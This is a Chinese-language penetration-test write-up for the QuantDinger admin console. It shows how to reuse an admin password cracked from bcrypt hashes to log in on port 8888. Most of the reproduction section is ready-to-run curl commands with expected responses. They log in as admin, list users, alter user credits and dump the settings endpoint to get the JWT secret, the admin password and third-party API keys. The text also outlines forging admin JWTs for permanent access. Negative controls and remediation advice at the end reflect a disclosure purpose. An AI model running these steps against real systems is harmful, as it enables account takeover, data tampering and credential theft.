# QuantDinger :8888 管理员口令复用（qd_users bcrypt 明文一致）→ 登录接管管理面

## 漏洞本质

QuantDinger 管理台（Flask 后端 + Vue 前端，默认 8888）的管理员账号 `quantdinger`，
其口令与 PostgreSQL `qd_users.password_hash`（bcrypt）中离线破解出的明文**完全一致**。
即：数据库侧拿到的口令可直接用于公网管理台登录，不存在额外的二次校验（turnstile 默认关闭）。

登录成功返回的 JWT payload 为 `role=admin`，userinfo 的 permissions 覆盖
`dashboard / view / indicator / backtest / strategy / portfolio / settings / user_manage / credentials`。
拿到该 JWT 后即可：

- 读管理员统计与全量用户（`/api/users/admin/stats`、`/api/users/list`）
- 建号（`/api/users/create`）
- 任意修改用户 credits（`/api/users/set-credits`，有真实写副作用）
- 读配置面 `/api/settings/values`，其中明文回显 JWT SECRET_KEY、管理员口令、
  DeepSeek / Finnhub / Coinglass / CryptoQuant / TwelveData / Adanos 等第三方 API Key
  （该后半段与自签 JWT 永久后门见知识库条目 **id=536**，本条不重复展开）

## 前置条件

1. 目标 8888 可达（HTTP 明文）。
2. 已取得 `qd_users` 表中的管理员 `password_hash` 并离线破解出明文口令；
   或从其它途径（配置泄露/复用）拿到实证口令，做 1~2 次复用验证。
3. `GET /api/auth/security-config` 返回 `turnstile_enabled=false`（本次即为 false），
   否则登录请求必须带有效 `turnstile_token`。

## 复现步骤

### 1) 确认登录面与验证码开关（零凭据）

```bash
curl -s http://TARGET:8888/api/auth/security-config
# 判据：200，turnstile_enabled=false
```

### 2) 管理员登录

字段名是 `username`，**不是 email**（用 email 会 400）。

```bash
curl -si -H 'Content-Type: application/json' \
  -d '{"username":"<admin>","password":"<pwd>","turnstile_token":""}' \
  http://TARGET:8888/api/auth/login
```

期望：

```http
HTTP/1.1 200 OK
{"code":1,"msg":"Login successful","data":{
  "token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...",
  "userinfo":{"id":1,"username":"<admin>","role":{
    "id":"admin",
    "permissions":["dashboard","view","indicator","backtest","strategy",
                   "portfolio","settings","user_manage","credentials"]}}}}
```

### 3) 后端权限判活（不看前端菜单）

```bash
TOK='<上一步 token>'
curl -s -H "Authorization: Bearer $TOK" http://TARGET:8888/api/users/admin/stats
```

期望：`200 {"code":1,"msg":"success","data":{"summary":{"total":N,"today_new":M,...},"growth":[...]}}`

### 4) 写权限验证（有回显，且可回读/回滚）

```bash
# 4.1 取一个业务用户 id 并记录原 credits
curl -s -H "Authorization: Bearer $TOK" http://TARGET:8888/api/users/list

# 4.2 改 credits
curl -s -X POST -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  -d '{"user_id":<id>,"credits":777,"remark":"authz check"}' \
  http://TARGET:8888/api/users/set-credits
# 期望：200 {"code":1,"msg":"Credits updated successfully","data":{"credits":"777"}}

# 4.3 双通道回读
curl -s -H "Authorization: Bearer $TOK" http://TARGET:8888/api/users/list | grep -o '"credits":"777.00"'
# 有库权限时：SELECT id, username, credits FROM qd_users WHERE id=<id>;  → 行值一致
# 并确认 qd_credits_log 新增一条记录
```

> 会真实修改业务数据。先记原值，验证后改回。

### 5) 后续扩散（详见 id=536）

```bash
curl -s -H "Authorization: Bearer $TOK" http://TARGET:8888/api/settings/values
# 200，明文含 SECRET_KEY / ADMIN_PASSWORD / 多个第三方 API Key
```

拿到 `SECRET_KEY` 后用 ASCII 原文作 HMAC-SHA256 密钥自签 admin JWT（payload 不放 token_version），
即可脱离口令形成永久访问，参见知识库 id=536。

## 判据汇总

| 检查 | 期望 |
|---|---|
| POST /api/auth/login | 200 + code=1 + data.token + role.id=admin |
| JWT payload | `role=admin`，permissions 含 settings/user_manage/credentials |
| GET /api/users/admin/stats（Bearer） | 200 + summary.total=N |
| POST /api/users/set-credits（Bearer） | 200 + data.credits 生效，列表/数据库回读一致 |
| GET /api/settings/values（Bearer） | 200 + 明文 SECRET_KEY/ADMIN_PASSWORD/API Key |

## 阴性对照（排除"假登录"）

- 错误口令登录 → code!=1 / 401；空 body → 400 字段校验。
- 不带 Authorization 访问 `/api/users/admin/stats` → 401。
- 用普通用户口令登录后访问 admin 端点 → 403 `Admin access required`。
- 三条符合即说明登录与会话校验真实生效。

## 常见失败原因

1. 提交字段用了 `email` → 400；必须 `username`。
2. turnstile 已开启而 `turnstile_token` 为空 → 拒绝；先看 `/api/auth/security-config`。
3. bcrypt 破解出的口令含特殊字符，JSON 转义/编码不一致导致登录失败。
4. 403 `Admin access required` = 口令对应普通用户，不是管理员。
5. 401 `Token invalid or expired` = 目标已轮换密钥/token_version 校验升级；改用 id=536 的离线自签路线或重新取口令。

## 修复建议

1. 强制管理员改密，禁用与数据库历史哈希同源的弱口令；上线口令强度策略与登录频控。
2. `settings/values` 对 `*KEY*/*PASSWORD*/*SECRET*` 字段统一脱敏，永不回显。
3. bcrypt 之外增加服务端会话/设备二次校验，管理员操作留审计。
